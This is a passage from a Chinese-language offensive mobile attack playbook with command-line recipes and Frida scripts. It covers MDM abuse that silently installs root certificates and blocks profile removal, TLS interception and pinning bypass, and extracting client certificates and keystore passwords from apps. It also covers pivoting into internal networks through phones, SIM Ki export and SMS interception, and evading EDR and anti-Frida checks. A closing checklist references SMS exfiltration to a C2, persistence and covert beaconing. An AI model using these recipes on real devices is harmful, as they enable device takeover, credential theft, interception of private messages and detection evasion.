`NSFileProtectionComplete` 的文件锁屏后读不到：先解锁，或走 `idevicedebug` 起进程后 dump；不加密备份里 `fileID` 为空的项要 `ifuse` 直读。

### 3.6 MDM 滥用
```bash
git clone https://github.com/micromdm/nanomdm && cd nanomdm && docker compose up -d    # API :9000，配 pushcert
curl -k --cert mdm.pem --key mdm.key https://[C2]:9000/v1/enroll/commands -d '{}'     # 设备报到
mdmctl -s https://[C2]:9000 apply -f install-profile.yaml && mdmctl -s https://[C2]:9000 push -udid [UDID]
```
| 命令 | 拿到什么 |
|---|---|
| `DeviceInformation` / `SecurityInfo` | UDID、序列号、系统版本、越狱标记、是否受监管 |
| `InstalledApplicationList` / `ProvisioningProfileList` | 全量包名 + 版本、描述文件 UUID 与组织 |
| `InstallProfile` / `InstallApplication` | 静默装根证书、全局代理、VPN、企业 App |
| `Restrictions` | 焊死「删除描述文件」与「装未知描述文件」 |
受监管设备才有静默安装与不可删描述文件；非监管设备装完可随时移除，投递脚本先用 `Restrictions` 焊入口。

---
## 四、移动端中间人
### 4.1 抓包环境
```bash
mitmproxy --mode regular --listen-port 8080 --set confdir=~/.mitm
mitmproxy --mode wireguard --listen-port 51820      # 也可 --mode transparent；手机装 WireGuard 配置即全流量，不配代理
openssl x509 -inform PEM -subject_hash_old -in ~/.mitm/mitmproxy-ca-cert.cer | head -1   # 例 c8750f0d
cp ~/.mitm/mitmproxy-ca-cert.cer /tmp/c8750f0d.0 && adb push /tmp/c8750f0d.0 /data/local/tmp/
adb shell su -c 'mount -o rw,remount /; cp /data/local/tmp/c8750f0d.0 /system/etc/security/cacerts/; chmod 644 /system/etc/security/cacerts/c8750f0d.0'
adb shell su -c 'cp /data/local/tmp/c8750f0d.0 /apex/com.android.conscrypt/cacerts/; mount -t tmpfs tmpfs /apex/com.android.conscrypt/cacerts'   # Android 14 需 bind mount
adb shell su -c 'cp /system/etc/security/cacerts/* /apex/com.android.conscrypt/cacerts/ && chmod 644 /apex/com.android.conscrypt/cacerts/*'
adb install -r MagiskTrustUserCerts.apk && adb reboot      # 重启后仍在的模块路线
# iOS：Safari 打开 http://[LHOST]:8080/mitmproxy-ca-cert.cer → 装描述文件 → 证书信任设置开全信任
```
免 root 抓 TLS 两条：`PCAPdroid`（VPNService 全量 + 内置解密，只覆盖信任用户 CA 的 App）、`apk-mitm`（改 `network_security_config` 后重签）。

### 4.2 JustTrustMe / TrustMeAlready
```bash
adb install -r JustTrustMe.apk && adb install -r TrustMeAlready.apk
adb shell am start -n org.lsposed.manager/.ui.activity.MainActivity    # LSPosed 里勾目标包
adb shell am force-stop com.[PKG] && adb shell monkey -p com.[PKG] 1   # 重启进程让模块生效
```
| 方案 | 覆盖点 | 适用 |
|---|---|---|
| `JustTrustMe` | TrustManager、SSLContext、OkHttp、HostnameVerifier | 老版 Xposed，广谱 |
| `TrustMeAlready` | 含 `CertificatePinner`、Conscrypt | LSPosed，Android 10-14 |
| `frida-multiple-unpinning` / `apk-mitm` | 上述全部 + 原生 `SSL_CTX`；改 `nsc` 的 trust-anchors | 无 root 走 gadget 或改包 |

### 4.3 双向认证：从 APK 取客户端证书
```bash
apktool d -s base.apk -o w && grep -rIl 'BEGIN CERTIFICATE\|BEGIN RSA PRIVATE KEY\|\.p12\|\.bks' w/assets w/res/raw w/res/values
keytool -list -v -keystore w/assets/client.bks -storetype BKS -provider org.bouncycastle.jce.provider.BouncyCastleProvider -storepass [PW]
keytool -importkeystore -srckeystore w/assets/client.bks -srcstoretype BKS -srcstorepass [PW] -destkeystore client.p12 -deststoretype PKCS12 -deststorepass pass
openssl pkcs12 -in client.p12 -nodes -out client.pem && openssl x509 -in client.pem -noout -subject -dates
mitmproxy --mode regular --set client_certs=client.pem
```
```javascript
Java.perform(function () {                    // 口令藏在代码里时，直接读 load 的第二个参数
  Java.use('java.security.KeyStore').load.overload('java.io.InputStream', '[C').implementation = function (i, p) {
    console.log('keystore pw=' + (p ? String(p) : '')); return this.load(i, p); };
  Java.registerClass({ name: 'x.nocert', implements: [Java.use('javax.net.ssl.X509KeyManager')], methods: {   // 反向：不送证书，验服务端是否真校验
    chooseClientAlias: function () { return null; }, chooseServerAlias: function () { return null; }, getCertificateChain: function () { return null; },
    getPrivateKey: function () { return null; }, getClientAliases: function () { return null; }, getServerAliases: function () { return null; }, getCertificate: function () { return null; } } });
});
```

---
## 五、移动端作为跳板
### 5.1 手机进内网：USB 共享 / 热点
```bash
adb shell svc usb setFunctions rndis                        # 手机变网卡，攻击机直接落内网段
adb shell settings put global tether_entitlement_check_state 0; adb shell cmd tethering start --wifi     # Android 11+ 命令行开热点
adb shell svc wifi enable; adb shell ip -4 addr show | grep -A2 rndis
adb forward tcp:8080 tcp:8080                               # 攻击机:8080 → 手机:8080
adb reverse tcp:4444 tcp:4444                               # 手机:4444 → 攻击机:4444，回连最稳
adb forward tcp:13389 tcp:3389                              # 经手机 App 转到同网段 3389
pkg install -y nmap openssh && sshd                         # Termux：8022
ssh -R 1080:127.0.0.1:1080 -N -f [ATT]
nmap -Pn -n -p22,80,443,445,3389,8080 10.0.0.0/24 -oG scan.txt
proxychains4 -f pc.conf nmap -sT -Pn 192.168.1.0/24         # 走手机 socks 出口
curl --socks5 127.0.0.1:1080 http://192.168.1.10/
```

### 5.2 通过 MDM / 企业 App 进内网
```bash
plutil -p /var/mobile/Library/Preferences/com.apple.networkextension.plist        # 越狱机读 per-app VPN
plutil -p "/var/preferences/SystemConfiguration/com.apple.vpn.managed.plist"
security find-identity -v -p codesigning                    # 备份恢复的 keychain 里找企业身份
openssl pkcs12 -in corp.p12 -nodes -out corp.pem
openvpn --config corp.ovpn --cert corp.pem --key corp.key --auth-nocache
curl --cert corp.pem --key corp.key -k https://[INTRANET]/api/whoami
mitmproxy --mode upstream:https://[INTRANET] --set client_certs=corp.pem
adb shell su -c 'ip route show table all | grep tun'        # Android VpnService 的 tun 与路由
```
最省事的 MDM 路径：`InstallProfile` 推全局代理指向攻击机，浏览器、App、系统更新全落明文可见通道。

### 5.3 SIM 卡 / 短信拦截
```bash
adb shell content query --uri content://sms --projection address:body:date:type
adb shell content query --uri content://mms-sms/conversations --projection snippet
git clone https://github.com/osmocom/pysim && cd pysim && ./pySim-shell.py -p 0
pySim-shell> verify_adm [ADM]        # 有 ADM 才能写卡
pySim-shell> export_usim
lpac chip info && lpac profile list  # eSIM profile 管理
osmo-nitb -c osmo.cfg ; osmo-bts-trx -c bts.cfg                         # 2G 降级（LimeSDR）
grgsm_livemon -f 935.2M -g 30 ; grgsm_decode -c capture.pcap -m SDCCH8 -t 3 -o sms.txt
```

---
## 六、检测与对抗
### 6.1 移动 EDR / MAM 的检测点
| 检测项 | Android 采集 | iOS/MDM 采集 |
|---|---|---|
| 无障碍服务 / 悬浮窗 | `settings get secure enabled_accessibility_services`、`appops get [PKG] SYSTEM_ALERT_WINDOW` | 无此概念 |
| 设备管理员 / 未知来源 | `dumpsys device_policy`、`settings get global install_non_market_apps` | `SecurityInfo` 的 supervised、`ProvisioningProfileList` 非商店 |
| root / 越狱 | `ro.build.tags`、`su` 路径、Play Integrity | `SecurityInfo` 的 jailbroken |
| Frida | `/proc/net/tcp` 的 27042、`maps` 里的 `frida-agent` | `_dyld_image_count`、MobileSubstrate |
| 代理 / VPN | `settings get global http_proxy`、`ip link show tun` | 全局代理 payload 是否已装 |
| MDM 客户端 | `pm list packages -d` 里 Intune/airwatch/jamf | `InstalledApplicationList` |
```bash
adb shell dumpsys device_policy | grep -iE 'admin|active'; adb shell pm list packages -d | grep -Ei 'mdm|intune|airwatch|jamf|mobileiron'
adb shell cat /proc/net/tcp | awk 'NR>1{print $2}' | grep -i ':69A2'       # 27042 十六进制
adb shell 'ps -A -o PID,NAME | grep -Ei "frida|gum-js|hluda"'; adb shell settings get global http_proxy
```
Play Integrity verdict 四组字段：`requestDetails`（nonce/包名/时间）、`appIntegrity`（`PLAY_RECOGNIZED`）、`deviceIntegrity`（`MEETS_DEVICE_INTEGRITY`/`MEETS_STRONG_INTEGRITY`）、`accountDetails`（`PLAY_STORE`/`PLAY_LICENSED`）。绕法两条：真机 + 官方签名包名送真实 verdict；hook `IntegrityManager` 伪造 token（服务端验签，只对自研校验有效）。

### 6.2 反调试 / 反 Frida 绕过
| 检测点 | 原理 | 绕过 |
|---|---|---|
| 端口 27042/27043 | `/proc/net/tcp` 扫默认端口 | `-l 0.0.0.0:4444`，或 strongR 版随机端口 |
| `maps` 含 `frida-agent`、`gum-js-loop` | 内存映射字符串 | gadget 改名 + hook `read` 过滤 maps |
| 线程名 `gmain`/`gdbus`/`pool-frida` | `/proc/self/task/*/comm` | hook `pthread_create` 改名 |
| `TracerPid` ≠ 0 | `/proc/self/status` | hook `sysctl` + 过滤 status 输出 |
| `Debug.isDebuggerConnected()` / `ptrace(PTRACE_TRACEME)` | Java 层、native 自保护 | hook 返回 false / `Interceptor.replace` 返回 0 |
| `0xcc`/`bkpt` 扫描 | 扫代码段 | 只在内存 patch，不留文件改动 |
| `frida-server` 进程名 / Xposed 类加载 | `ps`、ClassLoader 扫包 | 改名 + KernelSU 隐藏；Shamiko + DenyList |
```javascript
Java.perform(function () {
  Java.use('android.os.Debug').isDebuggerConnected.implementation = function () { return false; };
  Java.use('android.os.Debug').waitingForDebugger.implementation = function () { return false; };
});
Interceptor.replace(Module.findExportByName('libc.so', 'ptrace'), new NativeCallback(function () { return 0; }, 'long', ['int', 'int', 'pointer', 'pointer']));
var buf; Interceptor.attach(Module.findExportByName('libc.so', 'read'), {     // 读 maps 时抹掉 frida/gum 行
  onEnter: function (a) { buf = a[1]; },
  onLeave: function (r) { try { var s = buf.readUtf8String(r.toInt32());
    if (s && /frida|gum/.test(s)) { var c = s.split('\n').filter(function (l) { return !/frida|gum/.test(l); }).join('\n'); buf.writeUtf8String(c); r.replace(ptr(c.length)); } } catch (e) {} } });
```
```bash
adb push frida-server-16.7.19-android-arm64 /data/local/tmp/fsvc && adb shell su -c 'chmod 755 /data/local/tmp/fsvc; nohup /data/local/tmp/fsvc -l 0.0.0.0:4444 >/dev/null 2>&1 &'
frida -H [DEV]:4444 -f com.[PKG] -l antibypass.js --no-pause
```

---
## 七、工具清单
| 名称 | GitHub | 平台 | 用途 |
|---|---|---|---|
| Apktool | `iBotPeaches/Apktool` | 全平台 | 反编译/重打包，改 Manifest 与 smali |
| apksigner / zipalign / aapt2 | Android build-tools | 全平台 | v1-v4 重签、4 字节对齐、`dump badging` 读包信息 |
| jadx | `skylot/jadx` | 全平台 | dex→Java，搜固定、密钥、口令 |
| APKiD / apkleaks | `rednaga/APKiD` · `dwisiswant0/apkleaks` | 全平台 | 壳与编译器指纹识别、包内密钥/URL/口令扫描 |
| MobSF | `MobSF/Mobile-Security-Framework-MobSF` | 全平台 | 静态+动态一体的评估台 |
| drozer | `WithSecureLabs/drozer` | Android | 组件暴露面枚举、Provider 注入扫描 |
| Frida | `frida/frida` | 全平台 | 动态插桩，hook Java/native/ObjC |
| frida-gadget | `frida/frida` releases | Android/iOS | 免 root 注入，改名当普通 .so |
| frida-dexdump | `hluwa/frida-dexdump` | Android | 内存 DEX 全量 dump |
| frida-multiple-unpinning / frida-interception-and-unpinning | `codeshare.frida.re/@sowdust/frida-multiple-unpinning` · `httptoolkit/frida-interception-and-unpinning` | Android | 一把 hook 6 类固定实现；按 App 分发解固定 + 强代理 |
| objection | `sensepost/objection` | Android/iOS | 免脚本运行时操作 |
| JustTrustMe | `Fuzion24/JustTrustMe` | Android | Xposed 解固定（TrustManager 系） |
| TrustMeAlready | `ViRb3/TrustMeAlready` | Android | LSPosed 解固定，含 CertificatePinner |
| RootBeer | `scottyab/rootbeer` | Android | root 检测库（对照 hook 用） |
| Magisk | `topjohnwu/Magisk` | Android | root、DenyList、模块、系统证书注入 |
| Shamiko | `LSPosed/LSPosed.github.io/releases` | Android | 配 DenyList 做挂载与文件隐藏 |
| KernelSU | `tiann/KernelSU` | Android | 内核级 root + 痕迹清理 |
| LSPosed | `LSPosed/LSPosed` | Android | Xposed 框架，跑 JustTrustMe/TrustMeAlready |
| strongR-frida-android | `hzzheyang/strongR-frida-android` | Android | 去特征 frida-server，端口与名随机 |
| dpt-shell | `lianjia-tech/dpt-shell` | Android | 开源加壳（DEX 抽取 + DEX2C） |
| BlackDex | `CodingGay/BlackDex` | Android | 免 root 脱壳 |
| FART | `hanbinglengyue/FART` | Android | 函数级脱壳（需改 ROM） |
| movecert / AlwaysTrustUserCerts | `Magisk-Modules-Repo/movecert` · `NVISOsecurity/AlwaysTrustUserCerts` | Android | 用户 CA 转系统 CA；运行时信任用户证书（含 Android 14） |
| apk-mitm | `niklashigi/apk-mitm` | 全平台 | 改包放行用户 CA 与明文 |
| mitmproxy | `mitmproxy/mitmproxy` | 全平台 | 代理/透明/WireGuard/上游/mTLS 证书 |
| PCAPdroid | `emanuele-f/PCAPdroid` | Android | 免 root 全量抓包，内置解密 |
| Termux / static-binaries | `termux/termux-app` · `andrew-d/static-binaries` | Android | 手机侧 nmap/ssh/sshd/脚本；免安装 nmap/nc/socat |
| ios-deploy | `ios-control/ios-deploy` | macOS | 命令行装 ipa |
| libimobiledevice / ifuse | `libimobiledevice/libimobiledevice` · `libimobiledevice/ifuse` | 全平台 | `idevicebackup2`/`ideviceinfo`/`idevicesyslog`；挂载 iOS 文件系统（越狱机） |
| frida-ios-dump | `AloneMonkey/frida-ios-dump` | iOS | 砸壳，产出可 class-dump 的二进制 |
| frida-ios-hook | `noobpk/frida-ios-hook` | iOS | 脚本集：ssl-bypass、jb-bypass、UI dump |
| ssl-kill-switch2 | `nabla-c0d3/ssl-kill-switch2` | iOS | 越狱全局解固定 tweak |
| Shadow / Keychain-Dumper | `jjolano/shadow` · `ptoomey3/Keychain-Dumper` | iOS | per-app 越狱检测绕过；keychain 全量导出 |
| class-dump | `nygard/class-dump` | macOS | 从 Mach-O 导头文件 |
| AltStore | `rileytestut/AltStore` | iOS | 自签侧载 + 7 天续签 |
| Sideloadly | 站点 `sideloadly.io` | Win/macOS | 拖 ipa 自动重签侧载 |
| nanomdm | `micromdm/nanomdm` | 服务端 | 开源 MDM，推描述文件/装 App/收设备信息 |
| pySim / gr-gsm / lpac | `osmocom/pysim` · `bbourgy/gr-gsm` · `estkme-group/lpac` | 单板/Linux | SIM 读写克隆、GSM 空口抓包解 SMS、eSIM profile |

---

## 判据速查表（全 31 节）

| 节 | 前置 | 成功判据 | 失败特征 |
|---|---|---|---|
| §1.1 APK 最小结构与重打包签名 | `apktool`、`build-tools`（`zipalign`/`apksigner`/`aapt`）、签名库 `[KSS]`、`adb` 在线 | `apktool d` 输出目录里有 `AndroidManifest.xml`；`apksigner verify` 返回 `Verifies`；`aapt dump badging` 打出 `package: name='com.[PKG]'`；`adb install -r -g` 返回 `Success` | `INSTALL_FAILED_INVALID_APK`、`INSTALL_FAILED_NO_MATCHING_ABIS`、`INSTALL_FAILED_UPDATE_INCOMPATIBLE`、`apksigner verify` 出 `DOES NOT VERIFY`、`zipalign -c -v 4` 报 `FAILED` |
| §1.2 社工诱导安装（无障碍 / 设备管理器 / 悬浮窗） | APK 已装且带 `BIND_ACCESSIBILITY_SERVICE` 服务与 `BIND_DEVICE_ADMIN` receiver，`adb` 在线 | 无障碍服务生效：`adb shell settings get secure enabled_accessibility_services` 含包名；`adb shell dpm list-owners` 或 `dumpsys device_policy` 出现 `com.[PKG]/.AdminRc`；`appops get com.[PKG] SYSTEM_ALERT_WINDOW` 返回 `allow` | `dpm set-active-admin` 回 `Error: already an active admin`、`SecurityException`、`Permission Denial`、开关页里服务显示「已关闭」、`appops get` 返回 `default` |
| §1.3 免杀：改包特征清理 / gadget 注入 / 加壳 | 反编译目录 `work/`、对应 ABI 的 `frida-gadget-*.so`、`unzip`/`zipinfo`/`zipalign` | `unzip -l final.apk \| grep -E 'apktool.yml\|original/'` 无输出；`zipinfo -v` 无额外字段、时间戳统一；`zipalign -c -v 4 final.apk` 出 `Verification succesful`；`frida -H [DEV]:27042 -f com.[PKG] -l hook.js` 连上并出脚本日志 | `Failed to connect to remote frida-server`、`Process terminated`（一击即崩）、`APKiD` 报 `apktool`/`zipalign` 指纹、`INSTALL_FAILED_INVALID_APK` |
| §1.4 权限滥用组合：验证码拦截 | `RECEIVE_SMS`/`READ_SMS`/`READ_CONTACTS` 已授予，`SmsRc` 的 `intent-filter priority="999"` | 触发测试短信后 `[C2]` 收到 `f=<发件号>&b=<正文>`；`adb shell content query --uri content://sms/inbox` 有行返回；发端手机无通知弹出（`abortBroadcast()` 生效） | `Permission Denial: reading com.android.providers.telephony`、`SecurityException`、`content query` 回 `No result found`、系统短信 App 照常弹通知 |
| §1.5 无障碍服务实现骨架 | `res/xml/acc_cfg.xml` 里 `canRetrieveWindowContent="true"`、`flagRetrieveInteractiveWindows`，服务已启用 | `adb shell dumpsys accessibility \| grep -i com.[PKG]` 有绑定记录；`logcat` 打出 `onAccessibilityEvent` 的 `pkg=`；`getRootInActiveWindow()` 非 null，`findAccessibilityNodeInfosByText("允许")` 命中并点击成功 | `dumpsys accessibility` 无该包、`onServiceConnected` 不触发、`root == null` 持续、`SecurityException: not an accessibility service` |
| §1.6 后台保活 | `FOREGROUND_SERVICE_DATA_SYNC` 已声明、`JobScheduler` 周期 ≥ 900000ms、目标未在电池优化白名单 | `adb shell dumpsys jobscheduler \| grep -A4 com.[PKG]` 出现该 `JOB #u0a../7`；`dumpsys activity services com.[PKG]` 有 `isForeground=true`；`cmd deviceidle whitelist` 含包名；`am force-stop` 后 `ps -A \| grep com.[PKG]` 自动回来 | `dumpsys jobscheduler` 无该 job、`JobScheduler: stopped`、被 `Rarely used` 冻结、`Background execution not allowed` |
| §1.7 隐蔽通信 | 出网 443 可达、`[C2]` 挂在业务同款 CDN 后、`Host` 与 SNI 一致 | `[C2]` 的 `access.log` 出现 `okhttp/4.x` 的 `wss` 升级请求；`dumpsys jobscheduler` 里 `BeaconWorker` 有 15 分钟周期执行记录；WebSocket 收到服务端下发指令并回包 | `SSLHandshakeException`、`Failed to connect`、`ENETUNREACH`、`Doze` 下 Worker 不触发（`dumpsys deviceidle` 里 `mState=IDLE`） |
| §2.1 证书固定绕过（Android） | Frida server 在跑（或 gadget 已注入 / LSPosed 已勾目标包），`mitmproxy` 监听 8080 且 CA 已进信任区 | pinning 绕过：`mitmproxy` 能看到解密后的 HTTPS 请求（不再是 `Client closed connection`）；`objection -s "android sslpinning disable"` 回 `Success`；`logcat` 无 `Trust anchor for certification path not found` | `certificate pinning failure`、`SSLHandshakeException`、`javax.net.ssl.SSLPeerUnverifiedException`、`Client closed connection`、`Trust anchor for certification path not found` |
| §2.2 代理绕过 | 可 hook 或已改 `nsc.xml`；`[LHOST]:8080` 从手机可达 | `mitmproxy` 收到 App 业务请求（源 IP = 手机）；`ProxySelector.getDefault()` 返回 `HTTP @ [LHOST]:8080`；`settings get global http_proxy` 为空时照样走代理 | `ConnectException: failed to connect to /[LHOST]:8080`、`UnknownHostException`、`ERR_PROXY_CONNECTION_FAILED`、`mitmproxy` 侧无记录（流量仍直连） |
| §2.3 Root 检测绕过 | `RootBeer` 在目标内或检测点已确认；Frida 连接正常 | Root 检测绕过：`RootBeer` 的 `isRooted()` 返回 false；`detectRootManagementApps`/`checkForSuBinary`/`detectTestKeys`/`isSelinuxFlagInEnabled` 全 false；App 越过检测进主页 | `isRooted() == true`、`Root detected` 弹窗、`Your device is rooted` 后进程退出、`SecurityException`、`maps` 扫到 `frida-agent` |
| §2.4 模拟器检测绕过 | `Build`/`TelephonyManager`/`SensorManager` hook 脚本就位，或已换 `redroid`/Genymotion arm64 镜像 | `Build.FINGERPRINT` 打出 `google/panther/panther:14/...`；`getDeviceId` 返回 15 位非空；`File("/dev/qemu_pipe").exists()` 为 false；`getSensorList` 长度 ≥ 8 | `Emulator detected`、`This app is not supported on emulators`、`/dev/qemu_pipe` 仍存在、`SUPPORTED_ABIS` 含 `x86`、IMEI 全 0 |
| §2.5 数据提取 | `allowBackup=true`（`adb backup` 路线）或 `debuggable=true`（`run-as` 路线）或已有 root | `run-as` 成功：`ls /data/data/<pkg>` 有输出；`abe.jar unpack` 出 `[PKG].tar`；`sqlite3 app.db '.tables'` 列出表；`shared_prefs/*.xml` 里读到 `token` | `run-as: package not debuggable`、`adb: backup` 产出 0 字节 `.ab`、`Permission denied`、`tar: empty archive` |
| §2.6 Keystore 提取与使用 | `Cipher.doFinal`/`update` 与 `KeyStore.getEntry` hook 就位，或已 root 读到 `/data/misc/keystore` | Keystore：`keytool -list -keystore` 能列出别名（`-storetype BKS` 时打出 `Alias name:`）；hook 打出 `alias=` 与 `doFinal in=.. out=..` 十六进制；`openssl pkcs12 -in client.p12 -nodes` 导出私钥 PEM | `Keystore was tampered with, or password was incorrect`、`UnrecoverableKeyException`、`keytool error: java.io.IOException`、`getEntry` 私有材料为 null（TEE/StrongBox 绑定） |
| §2.7 组件劫持 | `dumpsys package` 里有 `exported=true` 且未声明 `android:permission`；`drozer` 可连 | 组件劫持：`adb shell am start -n pkg/.Activity` 返回 `Starting: Intent` 且 Activity 弹出；`am startservice` 后 `/sdcard/o.txt` 有内容；`content query --uri content://com.[PKG].provider/users` 打出全表 | `Unable to start activity`、`SecurityException`、`Permission Denial`、`Error: Activity not exported`、`ClassNotFoundException` |
| §2.8 WebView 攻击 | 桥对象名已知（`window.android`/`jsBridge`）、`setJavaScriptEnabled(true)`、能导航到自控 URL | `am start -d "javascript:..."` 后 `[C2]` 收到 cookie 或文件内容；`file:///data/data/com.[PKG]/shared_prefs/auth.xml` 在 WebView 内读出；`[bridge] xxx ->` 打出桥类名 | `ERR_ACCESS_DENIED`、`net::ERR_FILE_NOT_FOUND`、`TypeError: ... is undefined`（桥未暴露）、`@JavascriptInterface` 白名单挡住后无回连 |
| §2.9 Intent 重定向与 PendingIntent 滥用 | 目标 `ProxyActivity` 取 `getParcelableExtra("intent")` 后直接 `startActivity()`，或 PendingIntent 基 Intent 为空 + `FLAG_MUTABLE` | `am start -n com.[PKG]/.ProxyActivity --es extra_intent 'intent:#Intent;component=...;end'` 返回 `Starting: Intent` 且 `SecretActivity` 弹出；hook `getActivity` 打出 `flags=` 含 `FLAG_MUTABLE` 与 `comp=` | `Unable to start activity`、`SecurityException`、`Permission Denial: starting Intent`、`FLAG_IMMUTABLE` 使填充失效（`Intent has no component`） |
| §2.10 Deeplink 劫持 | `dumpsys package` 里有 `VIEW` 的 `intent-filter` 与 `scheme`；`assetlinks.json` 校验状态已知 | `am start -W -a android.intent.action.VIEW -d "com.[PKG]://open?url=https://[ATT]/phish"` 返回 `Status: ok` 且加载自控页；`curl -s https://[DOM]/.well-known/assetlinks.json` 回 404 或 `sha256` 不匹配（可抢注） | `Status: timeout`、`Error: Activity not started`、`assetlinks.json` 校验通过且 `autoVerify` 生效、`SecurityException` |
| §3.1 iOS 侧载（企业证书 / AltStore / TestFlight） | `manifest.plist` 的 `bundle-identifier` 与 ipa 内 `Info.plist` 一致；https 落地页可访问；`[UDID]` 已登记 | `plutil -lint manifest.plist` 回 `OK`；Safari 打开 `itms-services://?action=download-manifest&url=...` 弹安装并装完；`ios-deploy --bundle ... --id [UDID]` 打出 `installed`；`ideviceinstaller -l` 列表含 `com.[PKG]` | `Unable to Download App`、`A valid provisioning profile ... was not found`、`ApplicationVerificationFailed`、证书吊销后 `This app is no longer available` |
| §3.2 描述文件 `.mobileconfig` | `openssl smime -sign` 已签；`PayloadType` 组合正确（`com.apple.proxy.http.global`/`com.apple.vpn.managed`/`com.apple.security.root`） | 「设置 → 通用 → VPN与设备管理」出现该配置名；安装后全量 HTTP 走 `[LHOST]:8080`（`mitmproxy` 见流量）；「关于本机 → 证书信任设置」里根证书开关为开 | `Profile Installation Failed`、`The payload ... could not be verified`、`Invalid Profile`、iOS 12.2+ 未开证书信任导致 TLS 全挂 |
| §3.3 越狱检测绕过（iOS） | 越狱机 + `frida -U` 可用，或已装 Liberty Lite / Shadow / A-Bypass | `fileExistsAtPath:@"/Applications/Cydia.app"` 返回 false；`canOpenURL:@"cydia://"` 返回 false；`_dyld_image_count` 无 `MobileSubstrate`；App 越过检测进主页 | `Jailbreak detected` 弹窗后退出、文件存在性检测仍命中、`Substrate` 出现在 `_dyld` 列表、frida attach 被 `ptrace` 拒 |
| §3.4 证书固定绕过（iOS） | `SecTrustEvaluate`/`SecTrustEvaluateWithError` 可 patch；`mitmproxy` CA 已装并被信任 | `mitmproxy` 看到解密后的 HTTPS 请求（不再是 `Client closed connection`）；`SecTrustEvaluateWithError` 返回 1；`URLSession:didReceiveChallenge:` 走 `UseCredential` 分支 | `NSURLErrorServerCertificateUntrusted (-1202)`、`certificate pinning failure`、`SSLHandshakeException`、SSLKillSwitch 未重启目标 App 时无效 |
| §3.5 iOS 数据提取 | `[UDID]` 可配对、`libimobiledevice` 可用；加密备份时有口令；越狱机可 `ifuse` | `idevicebackup2 ... backup --full` 结束打出 `Backup Successful`；`sqlite3 Manifest.db "select ..."` 列出 `AppDomain-com.[PKG]` 行；`sha1(domain-path)` 对应的 `fileID` 文件可 `sqlite3` 打开；`keychain_dumper -a` 出 `svce`/`acct` 条目 | `Could not connect to lockdownd`、`Backup failed`、`Manifest.db` 里该 `domain` 无行、`NSFileProtectionComplete` 文件读出 0 字节 |
| §3.6 MDM 滥用（iOS） | `nanomdm` 已起、`pushcert` 配好、设备已通过 `.mobileconfig` 报到 | `mdmctl -s https://[C2]:9000 apply -f install-profile.yaml` 回 `pushed`；设备回传 `DeviceInformation`（UDID/序列号）；`InstalledApplicationList` 打出全量包名；静默装的描述文件出现在设备上 | `401 Unauthorized`（`pushcert` 主题不匹配）、设备显示受管但命令不入队、`Not a supervised device` 使 `InstallProfile` 被拒、APNs 无回执 |
| §4.1 抓包环境 | `mitmproxy` 起在 8080（regular/transparent/wireguard 任一）、CA 已进系统信任区或目标 App 信任用户 CA | 手机 `curl http://[LHOST]:8080/` 有 `mitmproxy` 回显；`settings get global http_proxy` 指向 `[LHOST]:8080`；`/system/etc/security/cacerts/` 下有 `<subject_hash_old>.0`；HTTPS 流在 `mitmproxy` 里解密可见 | `Client closed connection`、`TLS handshake failed`、`Certificate verify failed`、手机浏览器提示证书不受信任 |
| §4.2 JustTrustMe / TrustMeAlready | LSPosed 框架在位、模块已勾 `com.[PKG]`、进程已重启 | LSPosed 日志里对目标包 `hook success`；`am force-stop` + `monkey -p com.[PKG] 1` 后 `mitmproxy` 见解密流量 | 模块未勾 → `Client closed connection` 照旧；`module not loaded`、`ClassNotFoundException: okhttp3.CertificatePinner`（目标未用 OkHttp 时该 hook 空转） |
| §4.3 双向认证 mTLS | 从 `assets/`、`res/raw/` 定位到客户端证书；已拿到 keystore 口令（hook `KeyStore.load` 第二个参数） | `keytool -list -v -keystore w/assets/client.bks -storetype BKS ...` 打出别名与有效期；`openssl pkcs12 -in client.p12 -nodes -out client.pem` 出私钥；`mitmproxy --set client_certs=client.pem` 后服务端返回 200 | `SSLHandshakeException: handshake failed`、`bad_certificate`、`keystore password was incorrect`、服务端 403 提示证书不受信 |
| §5.1 手机进内网（USB 共享 / 热点） | root 或 `svc usb`/`cmd tethering` 可用；`adb forward`/`reverse` 通道空闲 | `svc usb setFunctions rndis` 后攻击机 `ip -4 addr` 出现新网卡并拿到内网段地址；`adb reverse tcp:4444 tcp:4444` 后手机侧 `nc 127.0.0.1 4444` 打通；`nmap -Pn -n -p22,445,3389 10.0.0.0/24 -oG scan.txt` 出 `open` 行 | `error: closed`（`adb reverse`）、`svc usb: not supported`、手机侧无 IPv4、`nmap` 全 `filtered` |
| §5.2 通过 MDM / 企业 App 进内网 | 已拿到企业身份（`corp.p12`/`corp.ovpn`）或 MDM 能推全局代理 | `curl --cert corp.pem --key corp.key -k https://[INTRANET]/api/whoami` 返回 200 与主体信息；`openvpn --config corp.ovpn` 打出 `Initialization Sequence Completed`；`ip route show table all \| grep tun` 有 tun 路由 | `AUTH_FAILED`（OpenVPN）、`SSL certificate problem`、`403`、`TLS handshake error`、无 tun 接口 |
| §5.3 SIM 卡 / 短信拦截 | 写卡需 `ADM` 密钥 + `pySim` + 读卡器；空口路线需 `LimeSDR` + `gr-gsm` | `pySim-shell.py` 的 `verify_adm [ADM]` 回 `ADM verified`；`export_usim` 出 IMSI/Ki/OPc；`content query --uri content://sms` 打印短信行；`grgsm_decode ... -o sms.txt` 出明文 SMS | `ADM not verified`、`Card error`、`content query` 返回空、`grgsm_decode` 报 `No SDCCH`、`lpac` 报 `ES9+ error` |
| §6.1 移动 EDR / MAM 的检测点 | `adb` 在线（Android），或 MDM 能拉 `SecurityInfo`/`InstalledApplicationList`（iOS） | `settings get secure enabled_accessibility_services` 打出包名、`dumpsys device_policy` 打出 active admin、`/proc/net/tcp` 里 `:69A2`（27042）命中、`pm list packages -d` 命中 `intune\|airwatch\|jamf`；Play Integrity 返回 `MEETS_DEVICE_INTEGRITY` | 全部查询返回空/`null`、`MEETS_STRONG_INTEGRITY` 判负、`dumpsys` 被 EDR 拦下（`Permission Denial`）、`pm list packages -d` 无 MDM 项 |
| §6.2 反调试 / 反 Frida 绕过 | `frida-server` 已改名 + 换端口（`-l 0.0.0.0:4444`）、maps 过滤脚本、`KernelSU`+`sukisu` 或 `Shamiko`+DenyList | `ps -A -o PID,NAME \| grep -Ei "frida\|gum-js\|hluda"` 无输出；`/proc/self/status` 的 `TracerPid: 0`；`Debug.isDebuggerConnected()` 返回 false；`frida -H [DEV]:4444 -f com.[PKG] -l hook.js` 正常注入并出日志 | `ptrace: Operation not permitted`、`Failed to spawn`、`Process terminated`（检测自杀）、`TracerPid` 非 0、`maps` 过滤后脚本读不到行 |
